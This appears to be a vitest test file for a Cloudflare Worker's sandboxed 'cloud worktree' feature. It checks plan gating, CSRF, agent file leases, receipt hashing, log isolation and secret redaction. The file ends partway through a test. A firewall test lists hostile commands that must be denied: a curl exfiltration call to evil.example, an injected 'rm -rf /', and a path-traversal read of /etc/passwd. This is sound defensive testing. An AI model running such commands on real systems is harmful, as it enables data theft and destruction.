import { sha256Hex } from "@ai-company/domain";
import { env } from "cloudflare:workers";
import { describe, expect, it, onTestFinished } from "vitest";
import worker from "../src/index";
import type { CfWorktreeContainerBinding } from "../src/v9-cloud-worktrees";
import { agentStub, createStudio, hire, organizationStub, roomStub, taskStub } from "./helpers";

const ctx = {
  waitUntil: () => {},
  passThroughOnException: () => {},
} as unknown as ExecutionContext;

function worktreeEnv(overrides: Record<string, unknown> = {}): Env {
  return {
    ...env,
    V9_CLOUD_WORKTREES_ENABLED: "1",
    W1_SECURITY_HARDENING_ENABLED: "1",
    ...overrides,
  } as Env;
}

async function issueOwnerSession(orgId: string, userId: string): Promise<string> {
  const issued = await organizationStub(orgId).issueHumanSession({
    orgId,
    actorType: "human",
    actorId: userId,
    ttlSeconds: 3600,
  });
  if (!issued.token) throw new Error("Missing owner token");
  return issued.token;
}

async function provisionRoomAgent(
  store: Awaited<ReturnType<typeof createStudio>>["store"],
  orgId: string,
  ownerId: string,
  roomId: string,
  displayName: string,
): Promise<{ employeeId: string; token: string }> {
  const owner = { orgId, actorType: "human" as const, actorId: ownerId };
  const emp = await hire(store, orgId, displayName);
  const empRole = await store.getRoleByCode(orgId, "employee");
  await organizationStub(orgId).adoptEmployee({
    ...owner,
    employeeId: emp.id,
  });
  await organizationStub(orgId).assignRole({
    ...owner,
    employeeId: emp.id,
    roleId: empRole!.id,
  });
  const joined = await roomStub(orgId, roomId).join({
    ...owner,
    roomId,
    employeeId: emp.id,
  });
  if (joined.decision !== "ALLOW") {
    throw new Error(`Room join failed: ${joined.reason}`);
  }
  const issued = await organizationStub(orgId).issueJoinCode({
    ...owner,
    employeeId: emp.id,
    scopes: ["room.read", "room.message.send", "task.create", "task.read", "task.accept"],
    ttlSeconds: 600,
  });
  if (!issued.code) throw new Error("Missing join code");
  const redeemed = await agentStub(orgId, emp.id).redeem({
    orgId,
    employeeId: emp.id,
    code: issued.code,
  });
  if (redeemed.decision !== "ALLOW" || !redeemed.token) {
    throw new Error(`Agent redeem failed: ${redeemed.reason}`);
  }
  return { employeeId: emp.id, token: redeemed.token };
}

async function setOrgBillingSubscription(input: {
  orgId: string;
  userId: string;
  planCode: "pro_monthly" | "team_monthly";
  seats?: number;
}): Promise<void> {
  const nowIso = new Date().toISOString();
  const periodEnd = new Date(Date.now() + 30 * 86_400_000).toISOString();
  const subId = `sub_wkt_${crypto.randomUUID().replaceAll("-", "").slice(0, 20)}`;
  await env.DB.prepare(
    `INSERT INTO billing_subscriptions (
       dodo_subscription_id, user_id, org_id, plan_code, provider_status,
       entitlement_status, seats, current_period_end, created_at, updated_at
     ) VALUES (?, ?, ?, ?, 'active', 'active', ?, ?, ?, ?)`,
  )
    .bind(
      subId,
      input.userId,
      input.orgId,
      input.planCode,
      input.seats ?? 1,
      periodEnd,
      nowIso,
      nowIso,
    )
    .run();
}

async function linkOrgRepo(input: {
  orgId: string;
  userId: string;
  repoFullName: string;
  installationId?: string;
  revokedAt?: string | null;
}): Promise<string> {
  const nowIso = new Date().toISOString();
  const installationId =
    input.installationId ?? `inst_wkt_${crypto.randomUUID().replaceAll("-", "").slice(0, 16)}`;
  await env.DB.prepare(
    `INSERT INTO github_installations (org_id, installation_id, account_login, created_at, revoked_at)
     VALUES (?, ?, 'hello-tako', ?, ?)`,
  )
    .bind(input.orgId, installationId, nowIso, input.revokedAt ?? null)
    .run();
  await env.DB.prepare(
    `INSERT INTO org_repos (org_id, repo_full_name, installation_id, default_branch, linked_by, created_at)
     VALUES (?, ?, ?, 'main', ?, ?)`,
  )
    .bind(input.orgId, input.repoFullName, installationId, input.userId, nowIso)
    .run();
  return installationId;
}

describe("Wave N3-C: Kumiro Cloud Worktrees & Sandbox Verified Receipts", () => {
  it("returns 404 FEATURE_DISABLED across all worktree routes when V9_CLOUD_WORKTREES_ENABLED='0'", async () => {
    const { store, org } = await createStudio("N3-C Flag Off Org");
    const room = await store.createRoom(org.id, { name: "Worktree Gate Room", departmentId: null });
    const ownerToken = await issueOwnerSession(org.id, org.createdByUserId);
    await setOrgBillingSubscription({
      orgId: org.id,
      userId: org.createdByUserId,
      planCode: "pro_monthly",
    });

    const offEnv = worktreeEnv({
      V9_CLOUD_WORKTREES_ENABLED: "0",
      W2_CF_SANDBOX_ENABLED: "1",
    });
    const fakeId = `wkt_${"a".repeat(32)}`;
    const endpoints: Array<[string, string]> = [
      ["POST", `/orgs/${org.id}/rooms/${room.id}/worktrees`],
      ["GET", `/orgs/${org.id}/rooms/${room.id}/worktrees`],
      ["GET", `/orgs/${org.id}/rooms/${room.id}/worktrees/${fakeId}/logs`],
      ["POST", `/orgs/${org.id}/rooms/${room.id}/worktrees/${fakeId}/rerun`],
    ];

    for (const [method, path] of endpoints) {
      const res = await worker.fetch(
        new Request(`https://placeholder-api.test${path}`, {
          method,
          headers: {
            authorization: `Bearer ${ownerToken}`,
            ...(method === "POST" ? { "content-type": "application/json" } : {}),
          },
          ...(method === "POST"
            ? {
                body: JSON.stringify({
                  repo_slug: "hello-tako/roomagent",
                  branch_name: "feat/off-check",
                  command: "pnpm test",
                }),
              }
            : {}),
        }),
        offEnv,
        ctx,
      );
      expect(res.status, `${method} ${path} must return 404 when flag is 0`).toBe(404);
      const body = (await res.json()) as { error?: { code?: string } };
      expect(body.error?.code).toBe("FEATURE_DISABLED");
    }
  });

  it("enforces Free 402 PLAN_UPGRADE_REQUIRED, ORG_ABUSE_LOCKED 403, Pro/Team 201, and cookie + double-submit CSRF parity", async () => {
    const onEnv = worktreeEnv({ ENV: "test" });

    // 1. Free workspace -> 402 PLAN_UPGRADE_REQUIRED
    const freeWs = await createStudio("N3-C Free Plan Org");
    const freeRoom = await freeWs.store.createRoom(freeWs.org.id, {
      name: "Free Worktree Room",
      departmentId: null,
    });
    const freeToken = await issueOwnerSession(freeWs.org.id, freeWs.org.createdByUserId);

    const freePost = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${freeWs.org.id}/rooms/${freeRoom.id}/worktrees`,
        {
          method: "POST",
          headers: {
            authorization: `Bearer ${freeToken}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "hello-tako/roomagent",
            branch_name: "feat/free-blocked",
            command: "pnpm test",
          }),
        },
      ),
      onEnv,
      ctx,
    );
    expect(freePost.status).toBe(402);
    const freeBody = (await freePost.json()) as {
      error: { code: string; required_plans: string[] };
      plan_tier: string;
      required_plans: string[];
    };
    expect(freeBody.error.code).toBe("PLAN_UPGRADE_REQUIRED");
    expect(freeBody.plan_tier).toBe("free");
    expect(freeBody.required_plans).toEqual(["pro", "team"]);

    // 2. ORG_ABUSE_LOCKED workspace -> 403 ORG_ABUSE_LOCKED (even with active Pro subscription)
    const lockedWs = await createStudio("N3-C Locked Org");
    const lockedRoom = await lockedWs.store.createRoom(lockedWs.org.id, {
      name: "Locked Worktree Room",
      departmentId: null,
    });
    const lockedToken = await issueOwnerSession(lockedWs.org.id, lockedWs.org.createdByUserId);
    await setOrgBillingSubscription({
      orgId: lockedWs.org.id,
      userId: lockedWs.org.createdByUserId,
      planCode: "pro_monthly",
    });
    await env.DB.prepare(
      `INSERT INTO w7_org_abuse_locks (org_id, locked, reason, locked_by, locked_at, unlocked_at)
       VALUES (?, 1, 'Abusive container egress attempts', 'admin_test', ?, NULL)`,
    )
      .bind(lockedWs.org.id, new Date().toISOString())
      .run();

    const lockedPost = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${lockedWs.org.id}/rooms/${lockedRoom.id}/worktrees`,
        {
          method: "POST",
          headers: {
            authorization: `Bearer ${lockedToken}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "hello-tako/roomagent",
            branch_name: "feat/locked-blocked",
            command: "pnpm test",
          }),
        },
      ),
      onEnv,
      ctx,
    );
    expect(lockedPost.status).toBe(403);
    expect(((await lockedPost.json()) as { error: { code: string } }).error.code).toBe(
      "ORG_ABUSE_LOCKED",
    );

    // 3. Pro (pro_monthly) workspace -> 201 authorized + cookie/CSRF double-submit parity
    const proWs = await createStudio("N3-C Pro Org");
    const proRoom = await proWs.store.createRoom(proWs.org.id, {
      name: "Pro Worktree Room",
      departmentId: null,
    });
    const proToken = await issueOwnerSession(proWs.org.id, proWs.org.createdByUserId);
    await setOrgBillingSubscription({
      orgId: proWs.org.id,
      userId: proWs.org.createdByUserId,
      planCode: "pro_monthly",
    });

    const proPost = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${proWs.org.id}/rooms/${proRoom.id}/worktrees`,
        {
          method: "POST",
          headers: {
            authorization: `Bearer ${proToken}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "Hello-Tako/RoomAgent",
            branch_name: "feat/pro-worktree",
            base_sha: "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2",
            command: "pnpm test",
          }),
        },
      ),
      onEnv,
      ctx,
    );
    expect(proPost.status).toBe(201);
    const proJson = (await proPost.json()) as {
      sandbox_verified: boolean;
      worktree: {
        id: string;
        plan_tier: string;
        repo_slug: string;
        network_policy: string;
        lease_status: string;
        verified_receipt_sha256: string | null;
      };
    };
    expect(proJson.sandbox_verified).toBe(true);
    expect(proJson.worktree.plan_tier).toBe("pro");
    expect(proJson.worktree.repo_slug).toBe("hello-tako/roomagent");
    expect(proJson.worktree.network_policy).toBe("isolated_no_internet");
    expect(proJson.worktree.lease_status).toBe("not_required");
    expect(proJson.worktree.verified_receipt_sha256).toMatch(/^[0-9a-f]{64}$/);

    // Cookie + double-submit CSRF verification on Pro workspace
    const rawSessionCookie = `sess_wkt_${"1".repeat(44)}`;
    const rawCsrfCookie = `csrf_wkt_${"2".repeat(44)}`;
    await env.DB.prepare(
      `INSERT INTO human_cookie_sessions
         (session_id, org_id, user_id, csrf_token_hash, created_at, revoked_at)
       VALUES (?, ?, ?, ?, ?, NULL)`,
    )
      .bind(
        await sha256Hex(rawSessionCookie),
        proWs.org.id,
        proWs.org.createdByUserId,
        await sha256Hex(rawCsrfCookie),
        new Date().toISOString(),
      )
      .run();
    onTestFinished(async () => {
      await env.DB.prepare(`DELETE FROM human_cookie_sessions WHERE org_id = ?`)
        .bind(proWs.org.id)
        .run();
    });

    const cookieHeader = `__Host-kumiro_session=${rawSessionCookie}; __Host-kumiro_csrf=${rawCsrfCookie}`;
    const missingCsrfPost = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${proWs.org.id}/rooms/${proRoom.id}/worktrees`,
        {
          method: "POST",
          headers: {
            cookie: cookieHeader,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "hello-tako/roomagent",
            branch_name: "feat/cookie-missing-csrf",
            command: "pwd",
          }),
        },
      ),
      onEnv,
      ctx,
    );
    expect(missingCsrfPost.status).toBe(403);

    const validCookiePost = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${proWs.org.id}/rooms/${proRoom.id}/worktrees`,
        {
          method: "POST",
          headers: {
            cookie: cookieHeader,
            "x-csrf-token": rawCsrfCookie,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "hello-tako/roomagent",
            branch_name: "feat/cookie-valid-csrf",
            command: "pwd",
          }),
        },
      ),
      onEnv,
      ctx,
    );
    expect(validCookiePost.status).toBe(201);

    // 4. Team (team_monthly) workspace -> 201 authorized with plan_tier === "team"
    const teamWs = await createStudio("N3-C Team Org");
    const teamRoom = await teamWs.store.createRoom(teamWs.org.id, {
      name: "Team Worktree Room",
      departmentId: null,
    });
    const teamToken = await issueOwnerSession(teamWs.org.id, teamWs.org.createdByUserId);
    await setOrgBillingSubscription({
      orgId: teamWs.org.id,
      userId: teamWs.org.createdByUserId,
      planCode: "team_monthly",
      seats: 4,
    });

    const teamPost = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${teamWs.org.id}/rooms/${teamRoom.id}/worktrees`,
        {
          method: "POST",
          headers: {
            authorization: `Bearer ${teamToken}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "hello-tako/roomagent",
            branch_name: "feat/team-worktree",
            command: "npm test",
          }),
        },
      ),
      onEnv,
      ctx,
    );
    expect(teamPost.status).toBe(201);
    const teamJson = (await teamPost.json()) as {
      sandbox_verified: boolean;
      worktree: { plan_tier: string };
    };
    expect(teamJson.sandbox_verified).toBe(true);
    expect(teamJson.worktree.plan_tier).toBe("team");
  });

  it("enforces deterministic TaskDO file leases (409 WORKTREE_LEASE_CONFLICT vs verified 64-hex SHA-256 receipt)", async () => {
    const onEnv = worktreeEnv();
    const { store, org } = await createStudio("N3-C Lease Guard Org");
    const room = await store.createRoom(org.id, { name: "Lease Guard Room", departmentId: null });
    await setOrgBillingSubscription({
      orgId: org.id,
      userId: org.createdByUserId,
      planCode: "pro_monthly",
    });

    const agentA = await provisionRoomAgent(store, org.id, org.createdByUserId, room.id, "Agent A");
    const agentB = await provisionRoomAgent(store, org.id, org.createdByUserId, room.id, "Agent B");

    // Create task_1 in room and claim/ack/start as Agent A
    const planned = await taskStub(org.id).plan({
      orgId: org.id,
      employeeId: agentA.employeeId,
      roomId: room.id,
      idempotencyKey: "n3c_lease_plan_1",
      tasks: [
        {
          key: "auth_task",
          title: "Harden auth login flow",
          objective: "Update src/auth/login.ts",
          work_kind: "coding",
          suggested_paths: ["src/auth/**"],
          depends_on: [],
        },
      ],
    });
    expect(planned.reason).toBe("ALLOWED");
    const task1Id = planned.tasks![0]!.id;

    expect(
      (
        await taskStub(org.id).claim({
          orgId: org.id,
          employeeId: agentA.employeeId,
          taskId: task1Id,
          idempotencyKey: "n3c_claim_task1",
        })
      ).decision,
    ).toBe("ALLOW");

    for (const cmd of ["ack", "start"] as const) {
      expect(
        (
          await taskStub(org.id).execute({
            orgId: org.id,
            actorType: "employee",
            actorId: agentA.employeeId,
            idempotencyKey: `n3c_${cmd}_task1`,
            command: cmd,
            taskId: task1Id,
            assigneeId: null,
            title: null,
            objective: null,
            roomId: null,
            dependsOn: [],
          })
        ).decision,
      ).toBe("ALLOW");
    }

    // Agent A acquires an active file lease on src/auth/** for task_1
    const leaseRes = await taskStub(org.id).acquireLease({
      orgId: org.id,
      employeeId: agentA.employeeId,
      taskId: task1Id,
      repo: "hello-tako/roomagent",
      paths: ["src/auth/**"],
      ttlS: 600,
      idempotencyKey: "n3c_lease_auth",
    });
    expect(leaseRes.decision).toBe("ALLOW");

    // 1. Agent B attempting Cloud Worktree run on src/auth/login.ts for task_1 -> 409 WORKTREE_LEASE_CONFLICT
    const agentBConflict = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentB.token}`,
          "x-employee-id": agentB.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/agent-b-intrusion",
          task_id: task1Id,
          target_paths: ["src/auth/login.ts"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(agentBConflict.status).toBe(409);
    const bConflictBody = (await agentBConflict.json()) as {
      error: { code: string };
      uncovered_paths: string[];
      holders: Array<{ employee_id: string; task_id: string; paths: string[] }>;
      worktree: {
        lease_status: string;
        status: string;
        exit_code: number;
        verified_receipt_sha256: string | null;
      };
    };
    expect(bConflictBody.error.code).toBe("WORKTREE_LEASE_CONFLICT");
    expect(bConflictBody.uncovered_paths).toEqual(["src/auth/login.ts"]);
    expect(bConflictBody.holders.some((h) => h.employee_id === agentA.employeeId)).toBe(true);
    expect(bConflictBody.worktree.lease_status).toBe("conflict");
    expect(bConflictBody.worktree.status).toBe("denied");
    expect(bConflictBody.worktree.exit_code).toBe(126);
    expect(bConflictBody.worktree.verified_receipt_sha256).toBeNull();

    // Agent B omitting task_id while targeting Agent A's leased path is also blocked (409)
    const agentBOmittedTaskConflict = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentB.token}`,
          "x-employee-id": agentB.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/agent-b-no-task-bypass",
          target_paths: ["src/auth/login.ts"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(agentBOmittedTaskConflict.status).toBe(409);

    // 2. Agent A targeting an uncovered path src/billing/charge.ts -> 409 WORKTREE_LEASE_CONFLICT
    const agentAUncovered = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentA.token}`,
          "x-employee-id": agentA.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/agent-a-uncovered",
          task_id: task1Id,
          target_paths: ["src/auth/login.ts", "src/billing/charge.ts"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(agentAUncovered.status).toBe(409);
    const uncoveredBody = (await agentAUncovered.json()) as {
      error: { code: string };
      uncovered_paths: string[];
      worktree: { verified_receipt_sha256: string | null };
    };
    expect(uncoveredBody.error.code).toBe("WORKTREE_LEASE_CONFLICT");
    expect(uncoveredBody.uncovered_paths).toEqual(["src/billing/charge.ts"]);
    expect(uncoveredBody.worktree.verified_receipt_sha256).toBeNull();

    // 3. Agent A with covered lease on src/auth/login.ts -> 201, lease_status: "verified", deterministic 64-hex receipt!
    const baseSha = "f".repeat(40);
    const agentAAllowed = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${agentA.token}`,
          "x-employee-id": agentA.employeeId,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "Hello-Tako/RoomAgent",
          branch_name: "feat/auth-hardening",
          base_sha: baseSha,
          task_id: task1Id,
          target_paths: ["src/auth/session.ts", "src/auth/login.ts"],
          command: "pnpm test",
        }),
      }),
      onEnv,
      ctx,
    );
    expect(agentAAllowed.status).toBe(201);
    const allowedBody = (await agentAAllowed.json()) as {
      sandbox_verified: boolean;
      worktree: {
        id: string;
        adapter: string;
        lease_status: string;
        status: string;
        exit_code: number;
        stdout_log: string;
        target_paths: string[];
        verified_receipt_sha256: string | null;
      };
    };
    expect(allowedBody.sandbox_verified).toBe(true);
    expect(allowedBody.worktree.lease_status).toBe("verified");
    expect(allowedBody.worktree.status).toBe("completed");
    expect(allowedBody.worktree.exit_code).toBe(0);
    expect(allowedBody.worktree.target_paths).toEqual(["src/auth/login.ts", "src/auth/session.ts"]);
    expect(allowedBody.worktree.verified_receipt_sha256).toMatch(/^[0-9a-f]{64}$/);

    // Independently recompute and verify the deterministic SHA-256 Sandbox Verified receipt
    const expectedReceipt = await sha256Hex(
      JSON.stringify({
        adapter: allowedBody.worktree.adapter,
        base_sha: baseSha,
        branch_name: "feat/auth-hardening",
        command: "pnpm test",
        employee_id: agentA.employeeId,
        exit_code: 0,
        lease_status: "verified",
        network_policy: "isolated_no_internet",
        org_id: org.id,
        repo_slug: "hello-tako/roomagent",
        room_id: room.id,
        stdout_sha256: await sha256Hex(allowedBody.worktree.stdout_log),
        target_paths: ["src/auth/login.ts", "src/auth/session.ts"],
        task_id: task1Id,
      }),
    );
    expect(allowedBody.worktree.verified_receipt_sha256).toBe(expectedReceipt);
  });

  it("enforces network isolation & command firewall, redacts container stdout secrets, isolates cross-tenant logs, and links rerun child receipts", async () => {
    const { store, org } = await createStudio("N3-C Container Firewall Org");
    const room = await store.createRoom(org.id, { name: "Firewall Room", departmentId: null });
    const siblingRoom = await store.createRoom(org.id, {
      name: "Sibling Isolation Room",
      departmentId: null,
    });
    const ownerToken = await issueOwnerSession(org.id, org.createdByUserId);
    await setOrgBillingSubscription({
      orgId: org.id,
      userId: org.createdByUserId,
      planCode: "team_monthly",
      seats: 3,
    });

    const foreignWs = await createStudio("N3-C Foreign Tenant Org");
    const foreignRoom = await foreignWs.store.createRoom(foreignWs.org.id, {
      name: "Foreign Room",
      departmentId: null,
    });
    const foreignAgent = await provisionRoomAgent(
      foreignWs.store,
      foreignWs.org.id,
      foreignWs.org.createdByUserId,
      foreignRoom.id,
      "Foreign Agent",
    );

    const containerCalls: Array<{
      command: string;
      options: Parameters<CfWorktreeContainerBinding["exec"]>[1];
    }> = [];
    let nextExitCode = 0;

    const customContainerBinding: CfWorktreeContainerBinding = {
      async exec(command, options) {
        containerCalls.push({ command, options });
        return {
          exitCode: nextExitCode,
          stdout: [
            `Verified ${options?.repoSlug}@${options?.branchName}`,
            ["OPENAI_API_KEY", "sk-proj-supersecretkeyvalue1234567890abcdef"].join("="),
            "gh_pat=ghp_1234567890abcdefghijklmnopqrstuvwxyzABCD",
          ].join("\n"),
          stderr: nextExitCode === 0 ? "" : "Test suite failed with 1 assertion error",
          durationMs: 42,
        };
      },
    };

    const containerEnv = worktreeEnv({
      CF_WORKTREE_CONTAINER: customContainerBinding,
    });

    const installationId = await linkOrgRepo({
      orgId: org.id,
      userId: org.createdByUserId,
      repoFullName: "hello-tako/roomagent",
    });
    onTestFinished(async () => {
      await env.DB.prepare(`DELETE FROM org_repos WHERE org_id = ?`).bind(org.id).run();
      await env.DB.prepare(`DELETE FROM github_installations WHERE installation_id = ?`)
        .bind(installationId)
        .run();
    });

    // 1. Command firewall denies curl exfiltration, shell metacharacters & raw secrets BEFORE invoking container binding
    for (const forbiddenCmd of [
      "curl https://evil.example/exfil",
      "pnpm test; rm -rf /",
      "ls ../etc/passwd",
      "echo sk-proj-supersecretkeyvalue1234567890abcdef",
    ]) {
      const deniedRes = await worker.fetch(
        new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees`, {
          method: "POST",
          headers: {
            authorization: `Bearer ${ownerToken}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo_slug: "hello-tako/roomagent",
            branch_name: "feat/firewall-block",
            command: forbiddenCmd,
          }),
        }),
        containerEnv,
        ctx,
      );
      expect(deniedRes.status, `Command must be denied: ${forbiddenCmd}`).toBe(403);
      const deniedBody = (await deniedRes.json()) as {
        error: { code: string };
        sandbox_verified: boolean;
        worktree: { status: string; verified_receipt_sha256: string | null };
      };
      expect(deniedBody.error.code).toBe("SANDBOX_COMMAND_DENIED");
      expect(deniedBody.sandbox_verified).toBe(false);
      expect(deniedBody.worktree.status).toBe("denied");
      expect(deniedBody.worktree.verified_receipt_sha256).toBeNull();
    }
    expect(containerCalls).toHaveLength(0);

    // 2. Non-zero exit code fails without minting a verified_receipt_sha256
    nextExitCode = 1;
    const failedRunRes = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${ownerToken}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/failing-check",
          command: "pytest -q",
        }),
      }),
      containerEnv,
      ctx,
    );
    expect(failedRunRes.status).toBe(201);
    const failedRunJson = (await failedRunRes.json()) as {
      sandbox_verified: boolean;
      worktree: { status: string; exit_code: number; verified_receipt_sha256: string | null };
    };
    expect(failedRunJson.sandbox_verified).toBe(false);
    expect(failedRunJson.worktree.status).toBe("failed");
    expect(failedRunJson.worktree.exit_code).toBe(1);
    expect(failedRunJson.worktree.verified_receipt_sha256).toBeNull();

    // 3. Valid container run enforces enableInternet: false + isolated_no_internet and redacts stdout secrets
    nextExitCode = 0;
    const baseSha = "1234567890abcdef1234567890abcdef12345678";
    const okRunRes = await worker.fetch(
      new Request(`https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees`, {
        method: "POST",
        headers: {
          authorization: `Bearer ${ownerToken}`,
          "content-type": "application/json",
        },
        body: JSON.stringify({
          repo_slug: "hello-tako/roomagent",
          branch_name: "feat/isolated-container",
          base_sha: baseSha,
          command: "pnpm --filter @ai-company/domain test",
        }),
      }),
      containerEnv,
      ctx,
    );
    expect(okRunRes.status).toBe(201);
    const okRunJson = (await okRunRes.json()) as {
      sandbox_verified: boolean;
      worktree: {
        id: string;
        adapter: string;
        network_policy: string;
        stdout_log: string;
        verified_receipt_sha256: string | null;
      };
    };
    expect(okRunJson.sandbox_verified).toBe(true);
    expect(okRunJson.worktree.adapter).toBe("cloudflare_container");
    expect(okRunJson.worktree.network_policy).toBe("isolated_no_internet");
    expect(okRunJson.worktree.verified_receipt_sha256).toMatch(/^[0-9a-f]{64}$/);
    expect(okRunJson.worktree.stdout_log).not.toContain("sk-proj-supersecretkeyvalue");
    expect(okRunJson.worktree.stdout_log).not.toContain("ghp_1234567890");
    expect(okRunJson.worktree.stdout_log).toContain("[REDACTED]");

    const lastContainerCall = containerCalls.at(-1)!;
    expect(lastContainerCall.command).toBe("pnpm --filter @ai-company/domain test");
    expect(lastContainerCall.options).toMatchObject({
      cwd: "/worktree",
      enableInternet: false,
      networkPolicy: "isolated_no_internet",
      repoSlug: "hello-tako/roomagent",
      branchName: "feat/isolated-container",
      baseSha,
    });

    const parentId = okRunJson.worktree.id;

    // 4. GET .../worktrees/:id/logs returns sanitized output and 404 across rooms & across tenants
    const logsRes = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees/${parentId}/logs`,
        {
          headers: { authorization: `Bearer ${ownerToken}` },
        },
      ),
      containerEnv,
      ctx,
    );
    expect(logsRes.status).toBe(200);
    const logsBody = (await logsRes.json()) as {
      worktree_id: string;
      status: string;
      exit_code: number;
      network_policy: string;
      adapter: string;
      stdout_log: string;
      verified_receipt_sha256: string | null;
      sandbox_verified: boolean;
    };
    expect(logsBody.worktree_id).toBe(parentId);
    expect(logsBody.status).toBe("completed");
    expect(logsBody.exit_code).toBe(0);
    expect(logsBody.network_policy).toBe("isolated_no_internet");
    expect(logsBody.adapter).toBe("cloudflare_container");
    expect(logsBody.sandbox_verified).toBe(true);
    expect(logsBody.stdout_log).not.toContain("sk-proj-supersecretkeyvalue");

    // Cross-room in same org -> 404
    const crossRoomLogs = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${org.id}/rooms/${siblingRoom.id}/worktrees/${parentId}/logs`,
        {
          headers: { authorization: `Bearer ${ownerToken}` },
        },
      ),
      containerEnv,
      ctx,
    );
    expect(crossRoomLogs.status).toBe(404);

    // Cross-tenant: foreign org URL with org A worktreeId -> 404, foreign human session against org A -> 401/404 denied
    const foreignToken = await issueOwnerSession(foreignWs.org.id, foreignWs.org.createdByUserId);
    const crossTenantOwnUrlLogs = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${foreignWs.org.id}/rooms/${foreignRoom.id}/worktrees/${parentId}/logs`,
        {
          headers: { authorization: `Bearer ${foreignToken}` },
        },
      ),
      containerEnv,
      ctx,
    );
    expect(crossTenantOwnUrlLogs.status).toBe(404);

    const crossTenantAgentLogs = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${foreignWs.org.id}/rooms/${foreignRoom.id}/worktrees/${parentId}/logs`,
        {
          headers: {
            authorization: `Bearer ${foreignAgent.token}`,
            "x-employee-id": foreignAgent.employeeId,
          },
        },
      ),
      containerEnv,
      ctx,
    );
    expect(crossTenantAgentLogs.status).toBe(404);

    // 5. POST .../worktrees/:id/rerun creates a linked child run (parent_worktree_id) with a fresh receipt
    const rerunRes = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees/${parentId}/rerun`,
        {
          method: "POST",
          headers: { authorization: `Bearer ${ownerToken}` },
        },
      ),
      containerEnv,
      ctx,
    );
    expect(rerunRes.status).toBe(201);
    const rerunBody = (await rerunRes.json()) as {
      parent_worktree_id: string;
      sandbox_verified: boolean;
      worktree: {
        id: string;
        parent_worktree_id: string | null;
        verified_receipt_sha256: string | null;
      };
    };
    expect(rerunBody.parent_worktree_id).toBe(parentId);
    expect(rerunBody.worktree.parent_worktree_id).toBe(parentId);
    expect(rerunBody.worktree.id).not.toBe(parentId);
    expect(rerunBody.sandbox_verified).toBe(true);
    expect(rerunBody.worktree.verified_receipt_sha256).toMatch(/^[0-9a-f]{64}$/);

    // 6. GET /orgs/:orgId/rooms/:roomId/worktrees lists room runs with limit support
    const listRes = await worker.fetch(
      new Request(
        `https://placeholder-api.test/orgs/${org.id}/rooms/${room.id}/worktrees?limit=10`,
        {
          headers: { authorization: `Bearer ${ownerToken}` },
        },
      ),
      containerEnv,
      ctx,
    );
    expect(listRes.status).toBe(200);
    const listBody = (await listRes.json()) as {
      worktrees: Array<{ id: string; parent_worktree_id: string | null }>;
    };
    expect(listBody.worktrees.some((w) => w.id === parentId)).toBe(true);
    expect(
      listBody.worktrees.some(
        (w) => w.id === rerunBody.worktree.id && w.parent_worktree_id === parentId,
      ),
    ).toBe(true);
    // Secret-containing denied commands are never persisted with [REDACTED] brackets in v9_cloud_worktrees
    const storedRedacted = await env.DB.prepare(
      `SELECT COUNT(*) AS cnt FROM v9_cloud_worktrees WHERE org_id = ? AND command LIKE '%[REDACTED]%'`,
    )
      .bind(org.id)
      .first<{ cnt: number }>();
    expect(storedRedacted?.cnt ?? 0).toBe(0);
  });

  it("enforces HIGH-6 & MED-3 hardening: omitted target_paths conflict, cross-room active lease conflict, expired lease no-grace rejection, human collision block, and CF_WORKTREE_CONTAINER org_repos ownership (403 REPO_NOT_LINKED)", async () => {
    const onEnv = worktreeEnv();
    const { store, org } = await createStudio("N3-C Hardened Lease Org");
    const room1 = await store.createRoom(org.id, { name: "Lease Room 1", departmentId: null });
